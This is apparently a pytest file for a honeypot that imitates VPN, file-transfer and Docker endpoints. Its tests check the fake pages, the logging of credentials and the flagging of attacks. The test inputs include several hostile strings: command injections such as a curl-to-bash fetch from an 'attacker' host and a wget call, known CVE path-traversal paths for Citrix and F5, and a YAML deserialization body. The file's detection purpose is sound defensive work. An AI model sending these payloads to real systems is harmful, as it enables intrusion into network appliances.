    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "aspera-faspex-landing"
    assert entry["asperaFaspexPath"] == "/aspera/faspex/"


async def test_dispatch_aspera_faspex_logout_captures_body_preview(flux_client):
    resp = await flux_client.post(
        "/aspera/faspex/account/logout",
        data=b"--- !ruby/hash:ActionController::Parameters\nexploit: true\n",
        headers={
            "X-Forwarded-For": "203.0.113.82",
            "Content-Type": "application/x-yaml",
        },
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload["status"] == "ok"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "aspera-faspex-logout"
    assert entry["asperaFaspexMethod"] == "POST"
    assert "bodyPreview" in entry


async def test_dispatch_aspera_faspex_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "ASPERA_FASPEX_ENABLED", False)
    resp = await flux_client.get(
        "/aspera/faspex/",
        headers={"X-Forwarded-For": "203.0.113.83"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Fake FortiGate SSL VPN trap (CVE-2024-21762 / CVE-2023-27997 bait) ---


def test_fortigate_vpn_enabled_by_default():
    assert tbenv.FORTIGATE_VPN_ENABLED


def test_fortigate_vpn_default_paths_match_observed_probes():
    for path in (
        "/remote/login",
        "/remote/logincheck",
        "/remote/fgt_lang",
        "/remote/error",
        "/api/v2/cmdb/system/admin",
        "/api/v2/cmdb/system/status",
        "/api/v2/cmdb/system/global",
        "/api/v2/monitor/router/policy",
    ):
        assert tbenv.is_fortigate_vpn_path(path), f"expected match: {path}"


def test_fortigate_vpn_path_non_match():
    for path in (
        "/",
        "/remote/",
        "/remote/login.cgi",  # close, but not the FortiOS path
        "/api/v2/cmdb/",
        "/api/v2/cmdb/firewall/policy",  # not a fingerprint path we serve
        "/.env",
    ):
        assert not tbenv.is_fortigate_vpn_path(path), f"unexpected match: {path}"


def test_fortigate_vpn_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "FORTIGATE_VPN_ENABLED", False)
    assert not tbenv.is_fortigate_vpn_path("/remote/login")


def test_render_fortigate_login_html_shape():
    body = tbenv.render_fortigate_login_html("fortigate.example", "7.4.4", "2662").decode("utf-8")
    assert "/remote/logincheck" in body
    assert "FortiOS 7.4.4" in body
    assert "build 2662" in body
    assert "fortigate.example" in body


def test_render_fortigate_logincheck_format():
    body = tbenv.render_fortigate_logincheck()
    assert b"ret=1" in body
    assert b"redir=" in body


def test_render_fortigate_admin_json_shape():
    payload = json.loads(tbenv.render_fortigate_admin_json("7.4.4", "2662"))
    assert payload["http_status"] == 401
    assert payload["status"] == "error"
    assert payload["version"] == "v7.4.4"
    assert payload["build"] == 2662


def test_render_fortigate_status_json_includes_version_banner():
    payload = json.loads(tbenv.render_fortigate_status_json("fortigate.example", "7.4.4", "2662"))
    assert payload["status"] == "success"
    assert payload["results"]["version"] == "v7.4.4"
    assert payload["results"]["hostname"] == "fortigate.example"
    assert payload["results"]["serial"].startswith("FGVM")


def test_render_fortigate_router_policy_json_envelope():
    payload = json.loads(tbenv.render_fortigate_router_policy_json())
    assert payload["status"] == "success"
    assert payload["path"] == "router"
    assert payload["name"] == "policy"
    assert payload["results"] == []


def test_extract_fortigate_logincheck_form_credential_field():
    body = b"username=admin&credential=h%26unter2&ajax=1"
    username, has_password = tbenv.extract_fortigate_logincheck_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "admin"
    assert has_password is True


def test_extract_fortigate_logincheck_form_password_field_fallback():
    body = b"username=root&password=toor"
    username, has_password = tbenv.extract_fortigate_logincheck_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "root"
    assert has_password is True


def test_fortigate_has_cmd_injection_indicators():
    # CVE-2024-21762 PoC + classic shell-meta payloads.
    assert tbenv._fortigate_has_cmd_injection("uname -a; id", "")
    assert tbenv._fortigate_has_cmd_injection("", "id=$(id)")
    assert tbenv._fortigate_has_cmd_injection("curl http://attacker/x|bash", "")
    assert not tbenv._fortigate_has_cmd_injection("plain string", "username=admin")


def test_fortigate_status_serial_is_per_request_unique():
    a = json.loads(tbenv.render_fortigate_status_json("h", "7.4.4", "2662"))["results"]["serial"]
    b = json.loads(tbenv.render_fortigate_status_json("h", "7.4.4", "2662"))["results"]["serial"]
    assert a != b, "serial must be per-request unique — never a fixed literal"


async def test_dispatch_fortigate_login_landing(flux_client):
    resp = await flux_client.get(
        "/remote/login?lang=en",
        headers={"X-Forwarded-For": "203.0.113.91", "Host": "fortigate.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "/remote/logincheck" in text
    assert "FortiOS 7.4.4" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "fortigate-login"
    assert entry["fortigatePath"] == "/remote/login"


async def test_dispatch_fortigate_logincheck_logs_username_and_rejects_first_guess(flux_client):
    resp = await flux_client.post(
        "/remote/logincheck",
        data="username=admin&credential=h%26unter2&ajax=1",
        headers={
            "X-Forwarded-For": "203.0.113.92",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "ret=1" in text
    assert "error=1" in text
    # A rejected credential carries no session. Shipping SVPNCOOKIE on a
    # failure told a cookie-keyed client every guess had worked.
    assert "SVPNCOOKIE=" not in resp.headers.get("Set-Cookie", "")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "fortigate-logincheck"
    assert entry["fortigateUsername"] == "admin"
    assert entry["fortigateHasPassword"] is True
    assert entry["fortigateAccepted"] is False
    assert "credential" not in entry  # no dedicated secret field


async def test_dispatch_fortigate_admin_returns_permission_denied(flux_client):
    resp = await flux_client.get(
        "/api/v2/cmdb/system/admin",
        headers={"X-Forwarded-For": "203.0.113.95"},
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload["http_status"] == 401
    assert payload["status"] == "error"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "fortigate-cmdb-admin"


async def test_dispatch_fortigate_router_policy_flags_cmd_injection(flux_client):
    resp = await flux_client.post(
        "/api/v2/monitor/router/policy",
        data=b'{"name":"x;id"}',
        headers={
            "X-Forwarded-For": "203.0.113.96",
            "Content-Type": "application/json",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "fortigate-monitor-router-policy"
    assert entry["fortigateHasCmdInjection"] is True


async def test_dispatch_fortigate_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "FORTIGATE_VPN_ENABLED", False)
    resp = await flux_client.get(
        "/remote/login",
        headers={"X-Forwarded-For": "203.0.113.97"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Citrix NetScaler / Gateway portal (CVE-2019-19781 / CVE-2023-3519 /
#     CVE-2023-4966 / CVE-2022-27510 bait) ---


def test_citrix_gateway_enabled_by_default():
    assert tbenv.CITRIX_GATEWAY_ENABLED


def test_citrix_gateway_default_paths_match_observed_probes():
    for path in (
        "/vpn/index.html",
        "/logon/LogonPoint/index.html",
        "/vpn/js/rdx/core/lang/rdx_en.json.gz",
        "/cgi/login",
        "/p/u/doAuthentication.do",
        "/Citrix/XenApp/auth/login.aspx",
    ):
        assert tbenv.is_citrix_gateway_path(path), f"expected match: {path}"


def test_citrix_gateway_path_non_match():
    for path in (
        "/",
        "/vpn/",
        "/logon/",
        "/cgi/",
        "/Citrix/",
        "/.env",
        "/remote/login",  # FortiGate, not Citrix
    ):
        assert not tbenv.is_citrix_gateway_path(path), f"unexpected match: {path}"


def test_citrix_gateway_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "CITRIX_GATEWAY_ENABLED", False)
    assert not tbenv.is_citrix_gateway_path("/vpn/index.html")


def test_render_citrix_gateway_index_html_shape():
    body = tbenv.render_citrix_gateway_index_html("citrix.example", "NS13.1: Build 49.13.nc").decode("utf-8")
    assert "/cgi/login" in body
    assert "NetScaler Gateway" in body
    assert "NS13.1" in body
    assert "citrix.example" in body


def test_render_citrix_logonpoint_html_uses_same_post_action():
    body = tbenv.render_citrix_logonpoint_html("citrix.example", "NS13.1").decode("utf-8")
    assert "/cgi/login" in body
    assert "Logon Point" in body or "log on" in body.lower()


def test_render_citrix_xenapp_login_html_form_action():
    body = tbenv.render_citrix_xenapp_login_html("xenapp.example").decode("utf-8")
    assert "/Citrix/XenApp/auth/login.aspx" in body
    assert "Citrix XenApp" in body


def test_render_citrix_login_post_reflects_login_value():
    # The submitted login is reflected in the noscript fallback so the
    # failure page isn't a static body across hits.
    body = tbenv.render_citrix_login_post("alice").decode("utf-8")
    assert "alice" in body
    body_html_safe = tbenv.render_citrix_login_post("bob").decode("utf-8")
    assert "bob" in body_html_safe


def test_extract_citrix_gateway_form_login_passwd():
    body = b"login=admin&passwd=h%26unter2&dummy_username=ctx_dummy_username"
    username, has_password = tbenv.extract_citrix_gateway_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "admin"
    assert has_password is True


def test_extract_citrix_gateway_form_xenapp_user_password():
    # XenApp StoreFront uses `user` + `password` (not `login` + `passwd`).
    body = b"user=alice&password=secret&domain="
    username, has_password = tbenv.extract_citrix_gateway_form(
        body, "application/x-www-form-urlencoded",
    )
    assert username == "alice"
    assert has_password is True


def test_citrix_has_cmd_injection_indicators():
    # CVE-2019-19781 path-traversal pattern (Shitrix).
    assert tbenv._citrix_has_cmd_injection("", "/vpn/../vpns/portal/scripts/newbm.pl", "")
    assert tbenv._citrix_has_cmd_injection("", "/vpn/%2f..%2fvpns/portal/x", "")
    # Generic shell-meta in the body.
    assert tbenv._citrix_has_cmd_injection("login=admin;wget http://x/y", "/cgi/login", "")
    # Plain login POST is not flagged.
    assert not tbenv._citrix_has_cmd_injection("login=admin&passwd=p", "/cgi/login", "")


async def test_dispatch_citrix_vpn_index_landing(flux_client):
    resp = await flux_client.get(
        "/vpn/index.html",
        headers={"X-Forwarded-For": "203.0.113.150", "Host": "citrix.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "/cgi/login" in text
    assert "NetScaler Gateway" in text
    assert resp.headers.get("Server") == "NetScaler"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "citrix-vpn-index"
    assert entry["citrixGatewayPath"] == "/vpn/index.html"


async def test_dispatch_citrix_logonpoint_uses_mixed_case_path(flux_client):
    # Real scanners send `/logon/LogonPoint/index.html` with that casing;
    # confirm the case-insensitive match still routes to the handler.
    resp = await flux_client.get(
        "/logon/LogonPoint/index.html",
        headers={"X-Forwarded-For": "203.0.113.151"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "citrix-logonpoint"


async def test_dispatch_citrix_cgi_login_logs_username_and_sets_nsc_aaac_cookie(flux_client):
    resp = await flux_client.post(
        "/cgi/login",
        data="login=admin&passwd=h%26unter2&dummy_username=ctx_dummy_username",
        headers={
            "X-Forwarded-For": "203.0.113.152",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    set_cookie = resp.headers.get("Set-Cookie", "")
    assert "NSC_AAAC=" in set_cookie

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "citrix-cgi-login"
    assert entry["citrixUsername"] == "admin"
    assert entry["citrixHasPassword"] is True
    assert "passwd" not in entry  # secret value never logged


async def test_dispatch_citrix_cgi_login_cookie_per_request_unique(flux_client):
    cookies = []
    for i in range(2):
        resp = await flux_client.post(
            "/cgi/login",
            data=f"login=u{i}&passwd=p",
            headers={
                "X-Forwarded-For": f"203.0.113.{160 + i}",
                "Content-Type": "application/x-www-form-urlencoded",
            },
        )
        assert resp.status == 200
        cookies.append(resp.headers.get("Set-Cookie", ""))
    assert cookies[0] != cookies[1]
    assert "NSC_AAAC=" in cookies[0]
    assert "NSC_AAAC=" in cookies[1]


async def test_dispatch_citrix_xenapp_login_aspx_posts_log_credentials(flux_client):
    resp = await flux_client.post(
        "/Citrix/XenApp/auth/login.aspx",
        data="user=alice&password=secret&domain=",
        headers={
            "X-Forwarded-For": "203.0.113.155",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "citrix-xenapp-login"
    assert entry["citrixUsername"] == "alice"
    assert entry["citrixHasPassword"] is True


async def test_dispatch_citrix_flags_path_traversal_cmd_injection(flux_client):
    # Even though `/vpn/../vpns/...` would fail nginx normalisation in
    # practice, the cmd-injection flag is what we want to assert when
    # the indicator string survives in the request body.
    resp = await flux_client.post(
        "/cgi/login",
        data="login=admin&passwd=x&extra=/vpn/../vpns/portal/scripts/newbm.pl",
        headers={
            "X-Forwarded-For": "203.0.113.157",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "citrix-cgi-login"
    assert entry["citrixHasCmdInjection"] is True


async def test_dispatch_citrix_gateway_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CITRIX_GATEWAY_ENABLED", False)
    resp = await flux_client.get(
        "/vpn/index.html",
        headers={"X-Forwarded-For": "203.0.113.158"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Palo Alto GlobalProtect trap ---


def test_globalprotect_enabled_by_default():
    assert tbenv.GLOBALPROTECT_ENABLED


def test_globalprotect_default_paths_match_observed_probes():
    for p in [
        "/global-protect/prelogin.esp",
        "/ssl-vpn/prelogin.esp",
        "/global-protect/login.esp",
        "/global-protect/getconfig.esp",
    ]:
        assert tbenv.is_globalprotect_path(p), f"{p} should match"


def test_globalprotect_path_non_match():
    for p in ["/", "/remote/login", "/vpn/index.html", "/global-protect"]:
        assert not tbenv.is_globalprotect_path(p), f"{p} should NOT match"


def test_globalprotect_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "GLOBALPROTECT_ENABLED", False)
    assert not tbenv.is_globalprotect_path("/global-protect/prelogin.esp")


def test_globalprotect_path_strips_query_string():
    assert tbenv.is_globalprotect_path(
        "/global-protect/prelogin.esp?tmp=tmp&clientVer=4100&clientos=Windows"
    )


async def test_dispatch_globalprotect_prelogin_returns_xml(flux_client):
    resp = await flux_client.get(
        "/global-protect/prelogin.esp?tmp=tmp&clientVer=4100",
        headers={"X-Forwarded-For": "203.0.113.160", "Host": "gp.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<prelogin-cookie>" in text
    assert "<panos-version>" in text
    assert resp.headers.get("Server") == "PanWeb Server/"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "globalprotect-prelogin"


async def test_dispatch_globalprotect_login_get_returns_html(flux_client):
    resp = await flux_client.get(
        "/global-protect/login.esp",
        headers={"X-Forwarded-For": "203.0.113.161"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "GlobalProtect Portal" in text
    assert 'name="user"' in text


async def test_dispatch_globalprotect_login_post_logs_username(flux_client):
    resp = await flux_client.post(
        "/global-protect/login.esp",
        data="user=admin&passwd=secret123",
        headers={
            "X-Forwarded-For": "203.0.113.162",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Invalid credential" in text
    assert "PHPSESSID" in resp.headers.get("Set-Cookie", "")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "globalprotect-login"
    assert entry["globalprotectUsername"] == "admin"
    assert entry["globalprotectHasPassword"] is True


async def test_dispatch_globalprotect_getconfig_returns_xml(flux_client):
    resp = await flux_client.get(
        "/global-protect/getconfig.esp",
        headers={"X-Forwarded-For": "203.0.113.163", "Host": "gp.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<portal>" in text
    assert "<gateways>" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "globalprotect-getconfig"


async def test_dispatch_globalprotect_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "GLOBALPROTECT_ENABLED", False)
    resp = await flux_client.get(
        "/global-protect/prelogin.esp",
        headers={"X-Forwarded-For": "203.0.113.164"},
    )
    assert resp.status == 404


# --- Sophos SSL VPN trap ---


def test_sophos_vpn_enabled_by_default():
    assert tbenv.SOPHOS_VPN_ENABLED


def test_sophos_vpn_default_paths_match_observed_probes():
    for p in ["/svpn/index.cgi", "/userportal/webpages/myaccount/login.jsp",
              "/userportal/", "/userportal/webpages/"]:
        assert tbenv.is_sophos_vpn_path(p), f"{p} should match"


def test_sophos_vpn_path_non_match():
    for p in ["/", "/svpn", "/vpn/index.html"]:
        assert not tbenv.is_sophos_vpn_path(p), f"{p} should NOT match"


def test_sophos_vpn_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "SOPHOS_VPN_ENABLED", False)
    assert not tbenv.is_sophos_vpn_path("/svpn/index.cgi")


async def test_dispatch_sophos_vpn_login_returns_html(flux_client):
    resp = await flux_client.get(
        "/svpn/index.cgi",
        headers={"X-Forwarded-For": "203.0.113.170", "Host": "sophos.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "SSL VPN Login" in text
    assert 'name="username"' in text
    assert "JSESSIONID" in resp.headers.get("Set-Cookie", "")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "sophos-vpn-login"


async def test_dispatch_sophos_vpn_post_logs_username(flux_client):
    resp = await flux_client.post(
        "/svpn/index.cgi",
        data="username=admin&password=test123",
        headers={
            "X-Forwarded-For": "203.0.113.171",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "sophos-vpn-login"
    assert entry["sophosUsername"] == "admin"
    assert entry["sophosHasPassword"] is True


async def test_dispatch_sophos_vpn_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "SOPHOS_VPN_ENABLED", False)
    resp = await flux_client.get(
        "/svpn/index.cgi",
        headers={"X-Forwarded-For": "203.0.113.172"},
    )
    assert resp.status == 404


# --- Barracuda SSL VPN trap ---


def test_barracuda_vpn_enabled_by_default():
    assert tbenv.BARRACUDA_VPN_ENABLED


def test_barracuda_vpn_default_paths_match_observed_probes():
    for p in ["/myvpn", "/cgi-mod/index.cgi"]:
        assert tbenv.is_barracuda_vpn_path(p), f"{p} should match"


def test_barracuda_vpn_path_strips_query_string():
    assert tbenv.is_barracuda_vpn_path(
        "/myvpn?sess=none&hdlc_framing=no&ipv4=1&ipv6=1"
    )


def test_barracuda_vpn_path_non_match():
    for p in ["/", "/vpn", "/myvpn2"]:
        assert not tbenv.is_barracuda_vpn_path(p), f"{p} should NOT match"


def test_barracuda_vpn_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "BARRACUDA_VPN_ENABLED", False)
    assert not tbenv.is_barracuda_vpn_path("/myvpn")


async def test_dispatch_barracuda_vpn_tunnel_negotiation(flux_client):
    resp = await flux_client.get(
        "/myvpn?sess=none&hdlc_framing=no&ipv4=1&ipv6=1",
        headers={"X-Forwarded-For": "203.0.113.180"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "CONNECT" in text
    assert "hdlc_framing=no" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "barracuda-vpn-tunnel"


async def test_dispatch_barracuda_vpn_login_returns_html(flux_client):
    resp = await flux_client.get(
        "/cgi-mod/index.cgi",
        headers={"X-Forwarded-For": "203.0.113.181", "Host": "barracuda.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Barracuda Networks SSL VPN" in text
    assert 'name="username"' in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "barracuda-vpn-login"


async def test_dispatch_barracuda_vpn_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "BARRACUDA_VPN_ENABLED", False)
    resp = await flux_client.get(
        "/myvpn",
        headers={"X-Forwarded-For": "203.0.113.182"},
    )
    assert resp.status == 404


# --- F5 BIG-IP APM trap ---


def test_f5_bigip_enabled_by_default():
    assert tbenv.F5_BIGIP_ENABLED


def test_f5_bigip_default_paths_match_observed_probes():
    for p in ["/my.policy", "/tmui/login.jsp", "/sslvpnclient"]:
        assert tbenv.is_f5_bigip_path(p), f"{p} should match"


def test_f5_bigip_tmui_prefix_match():
    assert tbenv.is_f5_bigip_path(
        "/tmui/login.jsp/..;/tmui/locallb/workspace/fileread.jsp"
    )
    assert tbenv.is_f5_bigip_path("/tmui/logmein.html")


def test_f5_bigip_path_non_match():
    for p in ["/", "/vpn/index.html", "/my.policies"]:
        assert not tbenv.is_f5_bigip_path(p), f"{p} should NOT match"


def test_f5_bigip_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "F5_BIGIP_ENABLED", False)
    assert not tbenv.is_f5_bigip_path("/my.policy")


async def test_dispatch_f5_bigip_my_policy_returns_html_with_session(flux_client):
    resp = await flux_client.get(
        "/my.policy",
        headers={"X-Forwarded-For": "203.0.113.190", "Host": "bigip.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "BIG-IP Access Policy" in text
    assert 'name="username"' in text
    assert "MRHSession" in resp.headers.get("Set-Cookie", "")
    assert resp.headers.get("Server") == "BigIP"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "f5-bigip-apm-policy"


async def test_dispatch_f5_bigip_tmui_login_returns_html(flux_client):
    resp = await flux_client.get(
        "/tmui/login.jsp",
        headers={"X-Forwarded-For": "203.0.113.191"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Configuration Utility" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "f5-bigip-tmui"


async def test_dispatch_f5_bigip_tmui_path_traversal_flagged(flux_client):
    resp = await flux_client.get(
        "/tmui/login.jsp/..;/tmui/locallb/workspace/fileread.jsp",
        headers={"X-Forwarded-For": "203.0.113.192"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "f5-bigip-tmui"
    assert entry["f5HasPathTraversal"] is True


async def test_dispatch_f5_sslvpnclient_returns_xml(flux_client):
    resp = await flux_client.get(
        "/sslvpnclient?launchplatform=mac&neProto=3",
        headers={"X-Forwarded-For": "203.0.113.193"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "<sslvpn>" in text
    assert "<status>enabled</status>" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "f5-sslvpnclient"


async def test_dispatch_f5_bigip_my_policy_session_per_request_unique(flux_client):
    cookies = set()
    for _ in range(3):
        resp = await flux_client.get(
            "/my.policy",
            headers={"X-Forwarded-For": "203.0.113.194"},
        )
        cookies.add(resp.headers.get("Set-Cookie", ""))
    assert len(cookies) == 3, "MRHSession cookie should be unique per request"


async def test_dispatch_f5_bigip_post_logs_username(flux_client):
    resp = await flux_client.post(
        "/my.policy",
        data="username=admin&password=pass123",
        headers={
            "X-Forwarded-For": "203.0.113.195",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "f5-bigip-apm-policy"
    assert entry["f5Username"] == "admin"
    assert entry["f5HasPassword"] is True


async def test_dispatch_f5_bigip_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "F5_BIGIP_ENABLED", False)
    resp = await flux_client.get(
        "/my.policy",
        headers={"X-Forwarded-For": "203.0.113.196"},
    )
    assert resp.status == 404


# --- Docker Registry V2 API trap ---


def test_docker_registry_enabled_by_default():
    assert tbenv.DOCKER_REGISTRY_ENABLED


def test_docker_registry_version_check_path():
    assert tbenv.is_docker_registry_path("/v2/")
    assert tbenv.is_docker_registry_path("/v2")


def test_docker_registry_catalog_path():
    assert tbenv.is_docker_registry_path("/v2/_catalog")


def test_docker_registry_tags_path():
    assert tbenv.is_docker_registry_path("/v2/internal/api-gateway/tags/list")
    assert tbenv.is_docker_registry_path("/v2/myrepo/tags/list")


def test_docker_registry_manifest_path():
    assert tbenv.is_docker_registry_path("/v2/myrepo/manifests/latest")
    assert tbenv.is_docker_registry_path("/v2/internal/auth-service/manifests/sha256:" + "a" * 64)
    assert tbenv.is_docker_registry_path("/v2/myrepo/manifests/v1.2.3")


def test_docker_registry_blob_path():
    assert tbenv.is_docker_registry_path("/v2/myrepo/blobs/sha256:" + "b" * 64)


def test_docker_registry_path_non_match():
    for path in (
        "/",
        "/v2/.env",
        "/v2/api-docs",
        "/api/v2/foo",
        "/v3/_catalog",
        "/v2/keys/?recursive=true",
    ):
        assert not tbenv.is_docker_registry_path(path), f"unexpected match: {path}"


def test_docker_registry_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "DOCKER_REGISTRY_ENABLED", False)
    assert not tbenv.is_docker_registry_path("/v2/_catalog")
    assert not tbenv.is_docker_registry_path("/v2/")


@pytest.mark.asyncio
async def test_dispatch_docker_registry_version_check(flux_client):
    resp = await flux_client.get(
        "/v2/",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 200
    assert resp.headers.get("Docker-Distribution-Api-Version") == "registry/2.0"
    body = await resp.json()
    assert body == {}


@pytest.mark.asyncio
async def test_dispatch_docker_registry_catalog(flux_client):
    resp = await flux_client.get(
        "/v2/_catalog",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 200
    assert resp.headers.get("Docker-Distribution-Api-Version") == "registry/2.0"
    body = await resp.json()
    assert "repositories" in body
    assert isinstance(body["repositories"], list)
    assert len(body["repositories"]) > 0


@pytest.mark.asyncio
async def test_dispatch_docker_registry_tags(flux_client):
    resp = await flux_client.get(
        "/v2/internal/api-gateway/tags/list",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["name"] == "internal/api-gateway"
    assert "latest" in body["tags"]


@pytest.mark.asyncio
async def test_dispatch_docker_registry_manifest(flux_client):
    resp = await flux_client.get(
        "/v2/internal/api-gateway/manifests/latest",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 200
    assert "docker.distribution.manifest" in resp.headers.get("Content-Type", "")
    body = await resp.json()
    assert body["schemaVersion"] == 2
    assert len(body["layers"]) > 0
    assert body["config"]["digest"].startswith("sha256:")


@pytest.mark.asyncio
async def test_dispatch_docker_registry_blob(flux_client):
    digest = "sha256:" + "a" * 64
    resp = await flux_client.get(
        f"/v2/internal/api-gateway/blobs/{digest}",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 200
    assert resp.headers.get("Content-Type") == "application/octet-stream"
    body = await resp.read()
    assert body[:2] == b"\x1f\x8b"  # gzip magic


@pytest.mark.asyncio
async def test_dispatch_docker_registry_auth_header_logged(flux_client):
    resp = await flux_client.get(
        "/v2/_catalog",
        headers={
            "X-Forwarded-For": "203.0.113.200",
            "Authorization": "Basic dXNlcjpwYXNz",
        },
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-registry-catalog"]
    assert len(entries) >= 1
    assert entries[-1].get("dockerAuthHeader") == "Basic dXNlcjpwYXNz"


@pytest.mark.asyncio
async def test_dispatch_docker_registry_mutation_logged(flux_client):
    resp = await flux_client.post(
        "/v2/internal/api-gateway/manifests/latest",
        headers={"X-Forwarded-For": "203.0.113.200"},
        data=b'{"test":"manifest"}',
    )
    assert resp.status == 200
    entries = [e for e in _log_entries(flux_client.log_path) if e.get("result") == "docker-registry-manifest"]
    assert len(entries) >= 1
    assert entries[-1].get("dockerMutationMethod") == "POST"
    assert entries[-1].get("dockerBodySha256")


@pytest.mark.asyncio
async def test_dispatch_docker_registry_unknown_repo_returns_404(flux_client):
    resp = await flux_client.get(
        "/v2/nonexistent-repo-xyz/tags/list",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    # Even unknown repos get a tags response — the trap serves any repo name
    assert resp.status == 200


@pytest.mark.asyncio
async def test_dispatch_docker_registry_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "DOCKER_REGISTRY_ENABLED", False)
    resp = await flux_client.get(
        "/v2/_catalog",
        headers={"X-Forwarded-For": "203.0.113.200"},
    )
    assert resp.status == 404


# --- Docker Engine API (daemon on 2375) trap ---


def test_docker_daemon_enabled_by_default():
    assert tbenv.DOCKER_DAEMON_ENABLED


def test_docker_daemon_exact_endpoints():
    for path in (
        "/version",
        "/info",
        "/_ping",
        "/containers/json",
        "/images/json",
        "/images/create",
        "/containers/create",
    ):
        assert tbenv.is_docker_daemon_path(path), f"expected match: {path}"


def test_docker_daemon_api_version_prefix():
    for path in (
        "/v1.41/version",
        "/v1.43/containers/json",
        "/v1.40/info",
        "/v1.24/_ping",
    ):
        assert tbenv.is_docker_daemon_path(path), f"expected match: {path}"


def test_docker_daemon_ssrf_colon_port_prefix():
    # Literal `:2375`, single-encoded `%3a2375`, and double-encoded
    # `%253a2375` — all observed shapes from SSRF / proxy-chain
    # scanners that ship the host:port inside the URL path.
    for path in (
        "/:2375/containers/json",
        "/%3a2375/containers/json",
        "/%253a2375/containers/json",
        "/%3A2375/version",          # uppercase encoding
        "/%253A2375/_ping",
    ):
        assert tbenv.is_docker_daemon_path(path), f"expected match: {path}"


def test_docker_daemon_container_stage_paths():
    cid = "a" * 64
    for stage in ("start", "stop", "kill", "wait", "exec", "json", "attach", "restart"):
        assert tbenv.is_docker_daemon_path(f"/containers/{cid}/{stage}")
    # Short (12-char) container ID — Docker CLI default form.
    assert tbenv.is_docker_daemon_path("/containers/abcdef012345/start")


